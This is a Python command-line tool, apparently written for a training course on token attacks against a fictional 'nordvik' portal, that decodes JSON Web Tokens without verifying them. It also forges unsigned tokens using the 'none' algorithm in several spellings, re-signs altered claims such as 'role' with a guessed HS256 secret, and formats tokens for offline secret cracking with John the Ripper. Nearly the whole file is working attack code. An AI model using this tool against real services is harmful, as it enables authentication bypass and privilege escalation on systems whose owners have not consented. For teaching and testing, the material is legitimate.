#!/usr/bin/python3 -I
"""Read, forge and sign JWTs (the attacker's helper for the A02 token lessons).

    jwt.py decode <token>
        prints the header and the claims as indented JSON, then "signature: <n> bytes" or "signature: none"
        (nothing is verified)
    jwt.py forge --alg <none|None|NONE> [--from <token>] <claim>=<value> ...
        prints "<header>.<claims>." with the header {"alg":"<alg>","typ":"JWT"} and no signature
    jwt.py sign --secret <secret> [--from <token>] <claim>=<value> ...
        prints an HS256 token signed with the secret
    jwt.py john <token>
        prints "<header>.<claims>#<hex signature>", the line John's HMAC-SHA256 format reads; a token that
        is not HS256 is refused ("This token is ES256: there is no shared secret to crack.", exit 1)

The claims start from --from's (decoded, never verified), else {"role":"customer","iss":"nordvik-portal",
"aud":"nordvik-app"}; each <claim>=<value> adds or replaces one (digits become a number). "iat" and "exp"
are set to now and now + 3600 unless given.
"""

import argparse
import base64
import hashlib
import hmac
import json
import re
import sys
import time

DEFAULT_CLAIMS = {"role": "customer", "iss": "nordvik-portal", "aud": "nordvik-app"}
LIFETIME = 3600


def fail(message):
    sys.exit("jwt.py: %s" % message)


def b64(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def unb64(text):
    if not re.fullmatch(r"[A-Za-z0-9_-]*", text):
        fail("not base64url: %r" % text[:40])
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def compact(obj):
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False)


def split(token):
    """(header, claims, signature bytes) of a token; nothing is verified."""
    parts = token.strip().split(".")
    if len(parts) != 3 or not parts[0] or not parts[1]:
        fail("a token has three parts: <header>.<claims>.<signature>")
    try:
        header = json.loads(unb64(parts[0]))
        claims = json.loads(unb64(parts[1]))
        signature = unb64(parts[2])
    except ValueError:
        fail("the header, the claims and the signature must be base64url (the first two JSON)")
    if not isinstance(header, dict) or not isinstance(claims, dict):
        fail("the header and the claims must be JSON objects")
    return header, claims, signature, parts[0], parts[1]


def claims_from(source, pairs):
    claims = dict(split(source)[1]) if source else dict(DEFAULT_CLAIMS)
    given = set()
    for pair in pairs:
        name, sep, value = pair.partition("=")
        if not sep or not name:
            fail("expected <claim>=<value>, got %r" % pair)
        claims[name] = int(value) if re.fullmatch(r"[0-9]{1,15}", value) else value
        given.add(name)
    now = int(time.time())
    if "iat" not in given:
        claims["iat"] = now
    if "exp" not in given:
        claims["exp"] = now + LIFETIME
    return claims


def decode(token):
    header, claims, signature, _, _ = split(token)
    print(json.dumps(header, indent=2, ensure_ascii=False))
    print(json.dumps(claims, indent=2, ensure_ascii=False))
    print("signature: %d bytes" % len(signature) if signature else "signature: none")


def forge(alg, source, pairs):
    print("%s.%s." % (b64(compact({"alg": alg, "typ": "JWT"}).encode()), b64(compact(claims_from(source, pairs)).encode())))


def sign(secret, source, pairs):
    data = "%s.%s" % (b64(compact({"alg": "HS256", "typ": "JWT"}).encode()), b64(compact(claims_from(source, pairs)).encode()))
    print("%s.%s" % (data, b64(hmac.new(secret.encode(), data.encode(), hashlib.sha256).digest())))


def john(token):
    header, _, signature, head, body = split(token)
    if not signature:
        fail("the token has no signature: there is nothing to crack")
    if header.get("alg") != "HS256":
        alg = header.get("alg")
        fail("This token is %s: there is no shared secret to crack." % (alg if isinstance(alg, str) and re.fullmatch(r"[A-Za-z0-9_-]{1,16}", alg) else "not HS256"))
    print("%s.%s#%s" % (head, body, signature.hex()))


def parser():
    p = argparse.ArgumentParser(prog="jwt.py", description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = p.add_subparsers(dest="command", required=True)
    sub.add_parser("decode").add_argument("token")
    sub.add_parser("john").add_argument("token")
    f = sub.add_parser("forge")
    f.add_argument("--alg", required=True, choices=["none", "None", "NONE"])
    f.add_argument("--from", dest="source")
    f.add_argument("claims", nargs="*")
    s = sub.add_parser("sign")
    s.add_argument("--secret", required=True)
    s.add_argument("--from", dest="source")
    s.add_argument("claims", nargs="*")
    return p


def main(argv):
    args = parser().parse_args(argv)
    if args.command == "decode":
        decode(args.token)
    elif args.command == "john":
        john(args.token)
    elif args.command == "forge":
        forge(args.alg, args.source, args.claims)
    else:
        sign(args.secret, args.source, args.claims)


if __name__ == "__main__":
    main(sys.argv[1:])
